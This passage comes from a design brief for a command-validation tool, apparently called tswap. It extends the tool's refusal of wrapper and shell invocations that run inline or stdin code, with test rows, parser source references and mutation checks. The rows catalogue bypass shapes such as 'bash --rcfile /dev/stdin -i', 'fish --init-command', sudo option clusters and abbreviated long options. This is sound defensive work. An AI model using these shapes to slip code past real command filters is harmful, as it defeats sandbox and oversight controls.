   `ShellWhenNoCommand`, so `CheckWrapper` refuses it with `NoCommandShell` (`:1402-1403`). The exception is when
   `OwnOptions` holds an option that sets a mode which runs nothing:
   - `-e`/`--edit` (`:351-354`; with no file it is a usage error, `:587`);
   - `-K`/`--remove-timestamp` (`:405-408`);
   - `-k`/`--reset-timestamp` alone (`:536-540`, `MODE_INVALIDATE`);
   - `-l`/`--list` (`:416-423`);
   - `-V`/`--version` (`:508-513`);
   - `-v`/`--validate` (`:502-505`);
   - help: `--help`, or `-h` when it is help.

   The parser decides when `-h` is help (`:268-269` `got_host_flag`, `:377-390`). `-h` is help when it ends a cluster
   (`-nh`), and when the word is exactly `-h` and no host word follows it. A host word is a next word that exists,
   doesn't start with `-`, and isn't an env var (`is_envar`, `:275-277`). So `sudo -h host` (no command) is a shell,
   and is refused. `-hhost` is a host too (`h::`, an attached value). The "next word" is read from `CheckWrapper`'s
   `args`, at the position after `-h`. A new private walk, `OwnOptionWords(program, args)`, yields `(word, index)`
   pairs for the option words only. A valued option's value word is skipped, not yielded. `OwnOptions` and the
   closing rule both use it (GLM r5 M-2, GLM r7 M-9, GLM r10 M5). A
   mode letter counts inside a cluster of sudo's no-value letters as well (`-nk`, `-nv`, `-ne`), as sudo's getopt
   reads it.

**Why refuse, not only list.** A list fixes today's options; the next util-linux option would open the same hole. The
closing rule is the broker's rule T applied to `run`. It doesn't break a documented use: no doc runs a trusted wrapper
with an option (`grep -rn "tswap run (sudo|doas|timeout|…) -" docs` finds none). Every existing test row's options are
modelled by the tables above: `sudo -E`, `-v`, `-l`, `-a`, `-s`, `-si`, `-Es`; `nice -n`; `stdbuf -o`; `time -f`;
`ionice -t`; `chrt -f`, and `-d -s …` (that row is refused; once `-s` is removed in step 1, the closing rule refuses
it, so don't add `-s` back to chrt's flags); `flock -c`, `-xc`; `doas -a`, `-s`; `chroot --userspec`; `taskset`. The taskset path
stays as it is (unclean options make every later word a program position), because `TasksetWalkTests` pins it.

### Rows (`RunWrapperOptionsTests`; `GetBlockedInvocation` not null for refused, null for allowed; refused rows also assert the `Program` in their column: the innermost refusing program, as `CheckWrapper`'s `Wrapped` keeps it)

Refused. Each was allowed before this brief, traced, with these exceptions (GLM r11 M8):
- W19 is refused today as `flock`;
- W13 to W15 and W20 pin the closing rule;
- W27 is refused today (`FlockRunsShell`);
- for W28 to W34 the brief's trace says allowed today (chrt's leading operand swallows a word), while GLM's traces
  say refused. The implementer records each one's outcome today in the report, and a row refused today is a pin.

| Row | argv | `Program` | Why |
|---|---|---|---|
| W1 | `["flock", "--start", "0", "/run/lock/x", "bash", "-c", "echo {{x}}"]` | `bash` | `--start` takes `0`; bash is the command |
| W2 | `["flock", "--length", "10", "/run/lock/x", "bash", "-c", "echo {{x}}"]` | `bash` | as W1 |
| W3 | `["flock", "--fd=3", "sh", "-ec", "echo {{x}}"]` | `sh` | with `--fd` there is no lock file; sh is the command (`-ec`, not `-c`, so `FlockRunsShell` doesn't catch it today) |
| W4 | `["chrt", "-d", "-P", "1000000", "0", "bash", "-c", "echo {{x}}"]` | `bash` | `-P` takes a value |
| W5 | `["chrt", "-r", "-X", "512", "10", "bash", "-c", "echo {{x}}"]` | `bash` | `-X` takes a value |
| W6 | `["chrt", "-o", "bash", "-c", "echo {{x}}"]` | `bash` | no priority: bash is the command |
| W7 | `["sudo", "-c", "staff", "bash", "-c", "echo {{x}}"]` | `bash` | `-c` (BSD login class) takes a value |
| W8 | `["sudo", "-c", "staff", "-s", "echo {{x}}"]` | `sudo` | the shell option after a valued `-c` (`OwnOptions` now sees `-s`) |
| W9 | `["sudo", "--login-class", "staff", "bash", "-c", "echo {{x}}"]` | `bash` | as W7 |
| W10 | `["time", "--output-file", "/tmp/t", "bash", "-c", "echo {{x}}"]` | `bash` | `--output-file` takes a value |
| W11 | `["timeout", "-fk", "5", "10", "bash", "-c", "echo {{x}}"]` | `bash` | a cluster ending in a valued letter |
| W12 | `["sudo", "-nu", "root", "bash", "-c", "echo {{x}}"]` | `bash` | as W11 |
| W13 | `["timeout", "--sig", "KILL", "5", "./tool", "{{x}}"]` | `timeout` | an abbreviation: the closing rule |
| W14 | `["nice", "--niceness", "5", "./tool", "{{x}}"]` | `nice` | an option nice doesn't have: the closing rule |
| W15 | `["sudo", "nice", "--sig", "./tool", "{{x}}"]` | `nice` | the closing rule behind another wrapper (`Program` is `nice`; the reason starts `'sudo' runs 'nice'`) |
| W16 | `["sudo", "-nc", "staff", "-s", "echo {{x}}"]` | `sudo` | a cluster ending in valued `c`: `OwnOptions` must skip `staff` to see `-s` |
| W17 | `["sudo", "A=B", "-s", "rev", "{{x}}"]` | `sudo` | an option after an env var operand (GLM r2 I-1) |
| W18 | `["sudo", "A=B", "-c", "staff", "-s", "rev", "{{x}}"]` | `sudo` | as W17, with a valued option between |
| W19 | `["flock", "--fd=3", "sh", "-c", "echo {{x}}"]` | `sh` | with `--fd`, `sh` is the command, not a lock file (today `FlockRunsShell` refuses it as `flock`) |
| W20 | `["flock", "-", "sh", "-ec", "echo {{x}}"]` | `flock` | a lone `-`: the closing rule |
| W21 | `["sudo", "-n"]` | `sudo` | no command, no mode option: sudo starts a shell (step 6) |
| W22 | `["sudo", "-h", "host"]` | `sudo` | `-h host` is a host, not help: no command, a shell |
| W23 | `["sudo", "A=B"]` | `sudo` | an env var and no command: a shell |
| W24 | `["sudo"]` | `sudo` | bare sudo: a shell |
| W25 | `["chroot", "--", "-d", "bash", "-c", "echo {{x}}"]` | `bash` | after `--`, `-d` is the new root and `bash -c` the command. Allowed today; refused after the change as `bash`, reason "runs inline code" (row in `RunWrapperOptionsTests`; MiMo r10 Minor 1) |
| W26 | `["chroot", "--", "-d", "install", "{{@cfg}}"]` (in `RunFileTokenTests`) | `install` | `GetFileTokenRefusal` refuses `install` as a program word through `ProgramWords` (`Validation.cs:225`, `:241-244`), which now lands on it after `--` |
| W28 | `["chrt", "-o", "--", "--", "bash", "-c", "echo {{x}}"]` | `bash` | chrt skips a second `--` (`chrt.c:689-690`) |
| W29 | `["chrt", "-b", "--", "--", "bash", "-c", "echo {{x}}"]` | `bash` | as W28 |
| W30 | `["chrt", "--", "10", "bash", "-c", "echo {{x}}"]` | `bash` | the priority rule after `--` (MiMo r10 Minor 5) |
| W31 | `["chrt", "-o", "--", "--", "install", "{{@cfg}}"]` (in `RunFileTokenTests`) | `install` | `ProgramPositions` lands on `install` after chrt's two `--` |
| W32 | `["chrt", "-f", "--", "10", "--", "bash", "-c", "echo {{x}}"]` | `bash` | the priority, then chrt's own `--` skip (GLM r11 C1) |
| W33 | `["chrt", "-r", "--", "10", "--", "bash", "-c", "echo {{x}}"]` | `bash` | as W32 |
| W34 | `["chrt", "10", "--", "bash", "-c", "echo {{x}}"]` | `bash` | getopt stops at `10`; the priority, then the `--` skip (MiMo r11 I3) |
| W27 | `["flock", "--", "/tmp/lock", "-c", "echo {{x}}"]` | `flock` | `FILE -c CMD` is decided after getopt (GLM r9 C1); refused today, kept refused |

W13, W14, W15 and W20 also assert the reason: `Contains("an option tswap doesn't know")`, and for W15 the prefix
`'sudo' runs 'nice'` (GLM r2 M-11).

After substitution (`CommandTests`, beside `Run_InlineCodeFlagFromATokenAfterSubstitution_IsRefused` (`:861-875`),
through `RunWithFlagAndCodeTokens` (`:880-895`): the refusal names the token, the code never runs, and the value is
never printed):

| Row | Value of `{{a}}` | Command | Why |
|---|---|---|---|
| C1 | `-chro` | `["sudo", "-{{a}}", "/", "python3", "-c", "{{b}}"]` | `-{{a}}` is passed over before substitution (it holds a token); after it, `--chro` is unexplained (controller ruling) |
| C2 | `--sig` | `["timeout", "{{a}}", "5", "python3", "-c", "{{b}}"]` | before substitution `{{a}}` is the duration; after it, `--sig` is unexplained (GLM r2 M-6) |

Both C rows also assert that the refused word's value (`-chro`, `--sig`) is printed in neither stream (MiMo r7
M-7).

Allowed:

| Row | argv |
|---|---|
| WL1 | `["flock", "-n", "/run/lock/x", "./tool", "{{x}}"]` |
| WL2 | `["flock", "--start", "0", "/run/lock/x", "./tool", "{{x}}"]` |
| WL3 | `["flock", "--fd", "3", "./tool", "{{x}}"]` |
| WL4 | `["chrt", "-o", "./tool", "{{x}}"]` and `["chrt", "-f", "10", "./tool", "{{x}}"]` |
| WL5 | `["sudo", "-c", "staff", "./tool", "{{x}}"]`, `["sudo", "-nu", "deploy", "./tool", "{{x}}"]`, `["sudo", "--preserve-env=PATH", "./tool", "{{x}}"]` |
| WL6 | `["timeout", "-s", "KILL", "5", "./tool", "{{x}}"]`, `["timeout", "-sKILL", "5", "./tool", "{{x}}"]`, `["timeout", "--signal=KILL", "5", "./tool", "{{x}}"]`, `["timeout", "--preserve-status", "5", "./tool", "{{x}}"]` |
| WL7 | `["nice", "-n", "5", "./tool", "{{x}}"]`, `["nice", "-10", "./tool", "{{x}}"]`, `["nice", "--5", "./tool", "{{x}}"]` |
| WL8 | `["time", "-v", "./tool", "{{x}}"]`, `["time", "--output-file", "/tmp/t", "./tool", "{{x}}"]` |
| WL10 | `["timeout", "-s9", "5", "./tool", "{{x}}"]`, `["nice", "-n5", "./tool", "{{x}}"]`, `["nice", "-+5", "./tool", "{{x}}"]`, `["sudo", "-hhost", "./tool", "{{x}}"]`, `["ionice", "-c2n0", "./tool", "{{x}}"]` (MiMo r2 M-K) |
| WL12 | `["sudo", "-e"]` (no file: a usage error, nothing runs; MiMo r8 Minor 6), `["sudo", "-v"]`, `["sudo", "-l"]`, `["sudo", "-k"]`, `["sudo", "-K"]`, `["sudo", "-V"]`, `["sudo", "-h"]`, `["sudo", "-h", "-n"]` (mode options with no command, step 6) |
| WL11 | `["sudo", "-u", "{{x}}", "./tool"]` and `["sudo", "-{{x}}", "./tool"]` (a word holding a token is passed over before substitution) |
| WL9 | `["setsid", "-w", "./tool", "{{x}}"]`, `["stdbuf", "-oL", "./tool", "{{x}}"]`, `["ionice", "-c2", "-n0", "./tool", "{{x}}"]`, `["doas", "-n", "./tool", "{{x}}"]`, `["chroot", "--skip-chdir", "/", "./tool", "{{x}}"]`, `["nohup", "./tool", "{{x}}"]` |

And every existing row of `InlineCodeBlockTests`, `TasksetWalkTests`, `BashLauncherRefusalTests` and `WslgWalkTests`
keeps its outcome (rule 5).

Break it once:
- Drop the new `WrapperValued` entries. The W rows stay refused (the closing rule then refuses the unknown options),
  so the evidence is the allowed rows: WL2, WL5's `-c` row and WL8's `--output-file` row must fail.
- `TakesNextWord` back to an exact match only, everywhere. WL5's `-nu` row must fail (the closing rule no longer
  explains `-nu`). W11 and W12 fail too, on their `Program` assertion: the closing rule refuses them as `timeout` and
  `sudo`, not as `bash` (GLM r2 M-2, MiMo r2 M-A).
- `OwnOptions` stopping at a `VAR=value` word again: W17 must fail.
- The closing rule judging words that hold a placeholder: WL11's `-{{x}}` row must fail (refused before
  substitution).
- Drop the closing rule's lone-`-` case: W20 must fail.
- `FlockRunsShell` keeping its lock-file shortcut under `--fd`: W19 must fail on `Program` (`flock`, not `sh`).
- Keep skipping `-` words after `--`: W25 and W26 must fail.
- `FlockRunsShell` stopping at `--`: W27 must fail.
- Drop chrt's second-`--` skip: W28, W29, W31, W32, W33 and W34 must fail. Move the skip ahead of the priority rule:
  W32, W33 and W34 must fail.
- `sudo` out of `ShellWhenNoCommand`: W21 to W24 must fail.
- Drop step 6's mode-option exception: WL12 must fail.
- Treat every exact `-h` as help: W22 must fail.
- Drop chrt's digits-only priority rule: W6 and W30 must fail.
- Drop flock's `--fd` operand rule: W3 must fail.
- `OwnOptions` without `TakesNextWord` (the rest unchanged): W16 must fail.
- Drop the closing rule: W13, W14 and W15 must fail.
- The closing rule explaining any `--` word, prefixes included: W13 must fail.
- Drop nice's legacy form from the closing rule: WL7's `-10` and `--5` must then be refused (the allowed theory
  fails).

## Task 3: the shells' own options

**What is wrong.** All the shells except fish share one syntax, `ShellSyntax` (`:504`: inline letters `cs`, valued
letters `oO`, `--rcfile`/`--init-file` taking the next word, `+` options). fish's entry differs only by `--command`
(`:511`). `CheckInterpreter` (`:1738-1792`) reads an unknown letter as a flag and an unknown `--` word as a flag with no
value, then takes the next other word as the script and stops. So it misses:
- inline or stdin options a shell has beyond `-c`/`-s`;
- a valued option it doesn't know, whose value it then takes for the script;
- a value that names stdin.

Verified (sources pinned below; bash on this machine, `bash --rcfile /dev/stdin -i ./x.sh` with harmless input, ran the
code read from stdin):
- **fish `-C`/`--init-command`** (the T68a report's item): `run` allows `fish -C 'echo {{x}}' ./x.fish` and
  `fish --init-command 'echo {{x}}' ./x.fish`.
- **fish's other valued options** (`-p`, `-d`, `-f`, `-D` and their long forms, and `--debug-output`) are read as flags,
  so `fish -p /tmp/p -c 'echo {{x}}'` passes: `/tmp/p` is taken as the script.
- **fish accepts abbreviated long options** (`--comm` for `--command`, `--init` for `--init-command`).
- **bash's `--rcfile`/`--init-file`** values are skipped unchecked, so `--rcfile /dev/stdin -i` reads code from stdin.
- **`-o stdin`** (dash, mksh, ash; zsh's `shinstdin`/`stdin`, also as `--shin-stdin`) is the same mode as `-s`.
- **zsh's `--emulate NAME`** takes a value.
- **mksh `-T NAME`** and **ksh93 `-A NAME`/`-R FILE`** take values.
- **tcsh/csh `-i` and `-t`** read from stdin just as `-s` does: they set `nofile`, so the first positional is not read as
  a script.

### The parsers

| Shell | Source | Inline / stdin | Valued (short; long) | Long options |
|---|---|---|---|---|
| `bash` | GNU bash 5.3.9 (Fedora `bash-5.3.9-3`): `bash --help` ("-ilrsD or -c command or -O shopt_option", "-abefhkmnptuvxBCEHPT or -o option", GNU long options) and bash(1) OPTIONS; tried: `--rcf` and `--rcfile=x` are "invalid option" (no abbreviations, no `=` form) | `c`; `s` | `o O`; `--rcfile --init-file` | `--debug --debugger --dump-po-strings --dump-strings --help --init-file --login --noediting --noprofile --norc --posix --pretty-print --rcfile --rpm-requires --restricted --verbose --version` (`--rpm-requires` is Fedora's) |
| `sh` | bash's table (`sh` may be bash or dash; dash rejects bash's long options, which only over-refuses) | as bash | as bash | as bash |
| `dash`, `ash` | dash 0a896bfccbef (git.kernel.org/pub/scm/utils/dash/dash.git; GitHub has no mirror of that commit), `src/options.c:66-80` (`optnames`, `"stdin"` at `:73`) | `c`; `s`, `-o stdin` | `o` | none |
| `zsh` | zsh-users/zsh fc0197106219, `Src/init.c:428-520` (`parseopts`: `--version`, `--help`, `--emulate NAME`, any other `--name` is the option `name` with `-` as `_`; `-o NAME`; `-c`; `-b`), `Src/options.c:248`, `:279` (`shinstdin`, its alias `stdin`), `:686-716` (`optlookup`: lower-cased, `_` removed, a `no` prefix negates) | `c`; `s`, `-o`/`--` names `shinstdin`, `stdin` | `o`; `--emulate` | option names (not closed) |
| `ksh` | ksh93/ksh 33b2131cc466, `src/cmd/ksh93/sh/args.c:140-215` (`optget` with `sh_optksh`; `A` and `o` take `opt_info.arg`, `R` the KIA file), `data/builtins.c:1581-1650` | `c`; `s` | `o A R` | none known: refused |
| `mksh` | MirBSD/mksh 341752823184, `sh_flags.opt:32-36` (`o:`, `T:`), `:151-152` (`-s`, long name `stdin`) | `c`; `s`, `-o stdin` | `o T` | none |
| `tcsh` | tcsh-org/tcsh deb2ee64d601, `sh.c:890-897` (`--version`, `--help` only as the first word), `:909-1045` (letters; `-b`: the next word is the script; `-c`; `-i`, `-s`, `-t` set `nofile`), `:1048-1052` (a script only when `nofile == 0`) | `c`; `s t i` | none | `--version --help` |
| `csh` | openbsd/src 03d53ff4bb1b, `bin/csh/csh.c:335-410` (as tcsh: `-i`, `-s`, `-t` set `nofile`), `:418` | `c`; `s t i` | none | none |
| `fish` | fish-shell/fish-shell fedc4bb3ec9f, `src/bin/fish.rs:221-244` (`"+hPilNnvc:C:p:d:f:D:o:"` and the long table); `crates/wgetopt/src/lib.rs:431-463`, `:520-521` (unique abbreviations of long options are accepted) | `c C` inline; stdin: none (`s` stays in `Inline`: fish rejects it) | short: `o p d f D` (fish has no `O`: left out); long: `--features --debug --debug-output --debug-stack-frames --profile --profile-startup` | `--command --init-command` (inline), `--interactive --login --no-config --no-execute --print-rusage-self --print-debug-categories --private --help --version` |

**Already closed, no change.** `cmd` (`:801-804`) is always refused: `/c` or `/k` runs inline code, and without them it
reads stdin. `pwsh` and `powershell` (`:806-818`) are refused for every prefix of `-Command`, `-EncodedCommand` and
`-CommandWithArgs` and for `-ec` and `-cwa` (`IsPowerShellInline`, `:1521-1526`, review fix F9). They are also refused
for an input path anywhere after them (H1, T51). Their positional rules are `CheckPwsh` and `CheckWindowsPowerShell`
(T49). A pwsh profile or `-SettingsFile` names a file, which `run`'s model allows like any script file (issue #105:
code must come from a file), and a stdin path there is already refused.

### Design

`InterpreterSyntax`'s fields after T69 (MiMo r7 M-2), stated once:
- existing: `Inline`, `InlineLong`, `Valued`, `ValuedLong`, `EndsOptions`, `Plus`, `AttachedOnly`, `ScriptOption`;
- new (eight):
  - `KnownLong`, `ClosedLong`, `InputValuedLong`, `StdinOptionNames`, `NextWordLetters` (Task 3);
  - `InputValued`, `KnownLongPrefixes` (ruby), and `ConditionalValued` (julia's `O` and `g`, each with its set of
    accepted values) (Task 4).

Task 3 introduces these:
- **`KnownLong`**: the long options that take no value.
- **`ClosedLong`**: when true, a `--name` or `--name=…` word whose name is in none of `InlineLong`, `ValuedLong` and
  `KnownLong` is refused: `'<shell> <word>': an option tswap doesn't know, or an abbreviation, which may take the next
  word or run code. Spell it as '<shell> --help' lists it.`
- **`InputValuedLong`**: long options whose value, separate or after `=`, is refused when `IsInputPath` holds, with
  today's stdin reason.
- **`StdinOptionNames`**: when true, an `-o`/`+o` value (separate, or attached as in `-ostdin` where the shell reads
  an attached value) that normalises to `stdin` or `shinstdin` is refused with the stdin reason. Normalising means
  ASCII lower-case with `_` and `-` removed. zsh's `parseopts` turns `-` into `_` (`init.c:474-477`), and `optlookup`
  lower-cases and drops `_` (`options.c:686-716`).
- **`NextWordLetters`** (round 4; it applies after `+` as after `-`, so the existing refused row `bash +o posix -c …`
  (`InlineCodeBlockTests.cs:45`) stays refused; GLM r6 Minor 4): letters that take the next word as their value while the rest of the cluster is
  still read as letters. bash does this for `-o`/`-O`, and dash for `-o`.
  - bash (verified here on bash 5.3.9 with a harmless `echo`): `bash -oc errexit 'echo …'` runs the `echo`, and
    `bash -ostdin x` reports "x: invalid option name".
  - dash: `options.c:225-242`, `minus_o(*argptr, val)` at `:234`, and then the loop goes on with the cluster's next
    letter.
  - `CheckInterpreter` reads each such letter as "skip one more word after this cluster" and goes on reading the
    cluster's letters. Today's `Valued` reading takes the rest of the cluster as the value, which hides the `c` in
    `-oc`. That is a fail-open today: `bash -oc errexit 'echo {{x}}'` is allowed.

Reason texts (GLM r3 M-4), with `Validation.Printable` words:
- `InputValuedLong`: `'<shell> <option> <value>' reads code from stdin or the terminal`, plus today's tail (`:1746`).
- `StdinOptionNames`: `'<shell> <option word>[ <value word>]' reads code from stdin`, plus the same tail. For example
  `'dash -o stdin'`, `'mksh -ostdin'`, `'zsh --shin-stdin'`.
- `ClosedLong`: as given above.

**Unknown letters** (controller item, round 4). Each shell's parser was checked for what it does with a letter it
doesn't know:
- These reject it with an error, so nothing runs: bash ("invalid option"), dash (`setoption`, `options.c:292`
  "Illegal option"), zsh (`options.c:624-625` "bad option"), ksh93 (`optget`), mksh, tcsh (`sh.c:1035-1037`
  `default:` → `stderror`), and fish (wgetopt).
- **OpenBSD csh ignores it**: its option switch (`csh.c:335-406`) has no `default:`. So no letter in csh's `Valued` may stop the scan:
  csh's `Valued` is empty, and every letter of a cluster is read.
- **A `Valued` letter must take a value in that shell.** A flag letter listed there makes the scan skip the next word,
  which can be `-c`. zsh's `-O` is `CORRECTALL`, a flag (`options.c:324`), so today `zsh -O -c 'echo {{x}}'` and
  `zsh -Oc 'echo {{x}}'` are allowed. `O` leaves zsh's `Valued`.
- A letter the shell rejects is dropped from `Valued` too. That is tighter: the next word is then checked, and the
  shell errors anyway. dash, ksh93, mksh, tcsh and fish have no `-O`.

As in Task 2, a word holding a placeholder (a `run` token or a broker `{name}`) is not judged by `ClosedLong` or
`StdinOptionNames` before substitution. `run` checks it again after substitution, and the broker's rule D still covers
it.

For zsh only, a `--name` word other than `--emulate`, `--help` and `--version` is an option name. It is refused when it
normalises to one of those two names, and otherwise passed over as a flag (zsh's option names aren't listed:
not closed).

The shell entries become, with `Plus: true` kept everywhere as today:

| Entry | `Inline` | `Valued` | `ValuedLong` | `InputValuedLong` | `KnownLong` | `ClosedLong` | `StdinOptionNames` | other |
|---|---|---|---|---|---|---|---|---|
| `bash`, `sh` | `cs` | (none) | `--rcfile --init-file` | the same two | the rest of bash's list | yes | yes | `NextWordLetters: "oO"` |
| `dash`, `ash` | `cs` | (none) | | | | yes | yes | `NextWordLetters: "o"` |
| `zsh` | `cs` | `o` | `--emulate` | | `--help --version` | no (option names) | yes, and its `--name` words | |
| `ksh` | `cs` | `oAR` | | | | yes | yes | |
| `mksh` | `cs` | `oT` | | | | yes | yes | |
| `tcsh` | `csti` | (none; tcsh has no `-o`/`-O`, `sh.c:909-1045`) | | | `--version --help` | yes | no | `b` is a plain letter |
| `csh` | `csti` | (none) | | | (none: `--version` is a letter cluster to OpenBSD csh, GLM r3 M-6) | yes | no | `b` is a plain letter |
| `fish` | `csC` | `opdfD` | fish's six | | fish's nine | yes | no | `InlineLong: ["--command", "--init-command"]` |

**What `--` does in each interpreter** (round 9, MiMo r8 Important 2). `CheckInterpreter` reads on after `--` in all
of them, and that is fail-closed for each:
- **bash, sh, dash, zsh, ksh, mksh:** `--` ends the options and the next word is the script. Reading on only
  over-refuses (`bash -- -c` names a script `-c`).
- **csh (OpenBSD):** no `--` case; `--` is a cluster of ignored letters, so the next `-c` is still read (`csh.c:335-406`).
  Reading on is required. Pin: `["csh", "--", "-c", "echo {{x}}"]` refused.
- **tcsh:** `--` is an unknown letter, which `stderror` reports (`sh.c:1035-1037`). Whether it is fatal is not
  verified; the pin is refused either way. Pin: `["tcsh", "--", "-c", "echo {{x}}"]`
  refused.
- **fish, python, node, perl, ruby, julia, lua, expect:** `--` ends the options and the next word is the script.
  Reading on over-refuses.
- **php:** `--` before the first operand means **no script file: php reads its code from stdin** (php-8.4.0 `php_cli.c:859-867` and `:880-891`; master `:866-875`, `:893-898`;
  `strcmp(argv[php_optind - 1], "--")`, then `:887-897`). Today `php -- ./x.php {{x}}` is allowed. Round 9 refuses a
  php `--` when no script option came before it: `-f`/`--file`, `-F`/`--process-file`, `-r`/`--run`,
  `-B`/`--process-begin`, `-R`/`--process-code` or `-E`/`--process-end` (MiMo r10 Minor 4), with the stdin reason. Row Y56.
- **tclsh, wish:** a first word `--` starts with `-`, so there is no script; refused by the first-word rule.
- **R, Rscript, jshell:** R's `--args` ends R's options, and is passed over. jshell is refused outright.

Pins (`InlineCodeBlockTests`): `csh -- -c`, `tcsh -- -c` refused; `["bash", "--", "./x.sh", "{{x}}"]` allowed
(existing shape, unaffected).

**T68a's `OptionRegionExplained`** (GLM r7 M-3) reads `NextWordLetters` as it reads `Valued`: each such letter
anywhere in a cluster takes one next word, which is passed over, and the cluster's later letters are still read
(MiMo r8 Minor 7). It is not taught `KnownLong`, so R100 stays
refused by rule D.

`b` is not `EndsOptions` (GLM r3 C-1). tcsh and csh read `-b` inside the cluster and stop option parsing only after
that word (`sh.c:921-923`, `csh.c:342-345`), so `tcsh -bc '…'` still runs `-c`'s command. `EndsOptions` returns at the
letter and would allow it.

`Valued` and `NextWordLetters` hold exactly the letters each parser gives a value. Leaving out a real value-taking
letter would loosen the check (its value would be read as the script). Listing a flag there opens a hole (zsh `-O`).
Listing a letter the shell rejects only hides the next word from the check, so such letters are left out. `ash` uses
dash's table: busybox ash's `ash.c` was not checked, so the table may over-refuse there (GLM r3 M-5). The `Inline`
letters `s`, `t` and `i` give today's inline reason, which already says "inline code" for `-s`.
With a script, `-i` makes bash, zsh, dash, ksh, mksh and fish run that script interactively and exit at its end.
They read no stdin afterwards (traced by GLM r7: bash `shell.c`, zsh, fish, mksh; ksh93 33b2131cc466 by GLM r10:
`main.c:319-320`, `:436-437`, `:503-537`; dash not verified, its source host being unreachable from here), so `i`
stays out of their `Inline`. Only tcsh and csh read stdin under `-i` (MiMo r7 M-10).

### Rows

These are added to `InlineCodeBlockTests` (theory placement as stated once under Task 1). Every refused row was
allowed before this brief, by trace through `CheckInterpreter`, except the pins named below.

Refused:

| Row | argv |
|---|---|
| X1 | `["fish", "-C", "echo {{x}}", "./x.fish"]` |
| X2 | `["fish", "--init-command", "echo {{x}}", "./x.fish"]` |
| X3 | `["fish", "--init-command=echo {{x}}", "./x.fish"]` |
| X4 | `["fish", "--init", "echo {{x}}", "./x.fish"]` (an abbreviation) |
| X5 | `["fish", "--comm", "echo {{x}}"]` (an abbreviation) |
| X6 | `["fish", "-p", "/tmp/p", "-c", "echo {{x}}"]` |
| X7 | `["fish", "--debug-output", "/tmp/d", "-c", "echo {{x}}"]` |
| X8 | `["fish", "--profile-s", "/tmp/p", "-c", "echo {{x}}"]` (an abbreviation) |
| X9 | `["bash", "--rcfile", "/dev/stdin", "-i", "./x.sh", "{{x}}"]` |
| X10 | `["bash", "--init-file", "/proc/self/fd/0", "-i", "./x.sh", "{{x}}"]` |
| X11 | `["dash", "-o", "stdin", "./x.sh", "{{x}}"]` |
| X12 | `["mksh", "-ostdin", "./x.sh", "{{x}}"]` |
| X13 | `["zsh", "-o", "SHIN_STDIN", "./x.zsh", "{{x}}"]` |
| X14 | `["zsh", "--shin-stdin", "./x.zsh", "{{x}}"]` |
| X15 | `["zsh", "--emulate", "sh", "-c", "echo {{x}}"]` |
| X16 | `["tcsh", "-i", "./x.csh", "{{x}}"]` |
| X17 | `["csh", "-t", "./x.csh", "{{x}}"]` |
| X18 | `["mksh", "-T", "tty2", "-c", "echo {{x}}"]` |
| X19 | `["ksh", "-A", "arr", "-c", "echo {{x}}"]` |
| X20 | `["bash", "--norcfile", "./x.sh", "{{x}}"]` (an unknown long option) |
| X21 | `["bash", "-oc", "errexit", "echo {{x}}"]` (verified on bash 5.3.9) |
| X22 | `["bash", "-Oc", "extglob", "echo {{x}}"]` (verified on bash 5.3.9) |
| X23 | `["dash", "-oc", "errexit", "echo {{x}}"]` |
| X24 | `["zsh", "-O", "-c", "echo {{x}}"]` |
| X25 | `["zsh", "-Oc", "echo {{x}}"]` |
| X26 | `["tcsh", "-bc", "echo {{x}}"]` |
| X27 | `["csh", "-bc", "echo {{x}}"]` |
| X28 | `["tcsh", "-bi", "./x.csh", "{{x}}"]` |
| X29 | `["tcsh", "-bs", "./x.csh", "{{x}}"]` |
| X30 | `["zsh", "-bc", "echo {{x}}"]` (a pin: zsh's `-b` stays a plain letter) |
| X31 | `["csh", "-oc", "echo {{x}}"]` |
| X32 | `["csh", "-o", "-c", "echo {{x}}"]` |
| X33 | `["csh", "-os", "./x.csh", "{{x}}"]` |

X26, X27, X29 and X30 are refused today and pin that this brief doesn't open them. Every other X row, X28 included,
is allowed today: `tcsh -bi ./x.csh` reads `./x.csh` as the script today, but `-i` sets `nofile` and tcsh reads stdin
(`sh.c:974-977`).
Each refused X row also asserts its reason fragment (GLM r3 M-8):
- "runs inline code": X1-X3, X6, X7, X15, X16, X17, X18, X19, X21-X33 except the next line's (the `Inline` letters
  `s`, `t`, `i` give today's inline reason, GLM r5 M-1);
- "an option tswap doesn't know": X4, X5, X8, X20;
- "reads code from stdin": X9-X14 (`InputValuedLong` and `StdinOptionNames`).

Allowed:

| Row | argv |
|---|---|
| XL1 | `["bash", "--norc", "--rcfile", "./rc", "./x.sh", "{{x}}"]` |
| XL2 | `["fish", "--no-config", "./x.fish", "{{x}}"]` and `["fish", "--debug-output", "/tmp/d", "./x.fish", "{{x}}"]` |
| XL3 | `["zsh", "-o", "errexit", "./x.zsh", "{{x}}"]` and `["zsh", "--no-rcs", "./x.zsh", "{{x}}"]` |
| XL4 | `["dash", "-o", "errexit", "./x.sh", "{{x}}"]` |
| XL5 | `["tcsh", "-f", "./x.csh", "{{x}}"]` |
| XL6 | `["ksh", "-o", "pipefail", "./x.ksh", "{{x}}"]` |
| XL7 | `["tcsh", "-b", "./x.csh", "{{x}}"]` and `["bash", "-eo", "pipefail", "./x.sh", "{{x}}"]` |

Every existing row of `InlineCodeBlockTests` and `EndToEndTests` (`zsh -f ./capture.zsh`, `:2076`) keeps its outcome.

Break it once:
- fish without `C` in `Inline`: X1 must fail.
- fish's `InlineLong` without `--init-command`: X2 and X3 must fail. X4 stays refused by `ClosedLong`.
- `ClosedLong` false for every shell: X4, X5, X8 and X20 must fail.
- fish's `Valued` back to `oO`: X6 must fail.
- fish's `ValuedLong` empty: XL2's `--debug-output` row must fail. `ClosedLong` refuses it, and X7 stays refused.
- `InputValuedLong` empty: X9 and X10 must fail.
- `StdinOptionNames` false: X11, X12 and X13 must fail. zsh's `--name` check dropped: X14 must fail.
- zsh's `ValuedLong` without `--emulate`: X15 must fail.
- tcsh and csh `Inline` back to `cs`: X16, X17 and X28 must fail.
- mksh without `T`: X18 must fail. ksh without `A`: X19 must fail.
- `EndsOptions: "b"` back on tcsh and csh: X26 to X29 must fail.
- `o` back in csh's `Valued`: X31, X32 and X33 must fail.
- bash's `o`/`O` and dash's `o` read as `Valued` (the rest of the cluster) instead of `NextWordLetters`: X21, X22 and
  X23 must fail.
- `O` back in zsh's `Valued`: X24 and X25 must fail.

## Task 4: interpreters' module, eval and interactive options

**What is wrong.**
- **python `-m`.** `PythonSyntax` (`:530`) has `EndsOptions: "m"`, so `CheckInterpreter` returns at `-m` and allows
  any module. Several standard-library modules run code from their arguments or from stdin:
  - `python3 -m code` and `-m asyncio` (a REPL on stdin);
  - `-m timeit 'stmt'` (statements from argv);
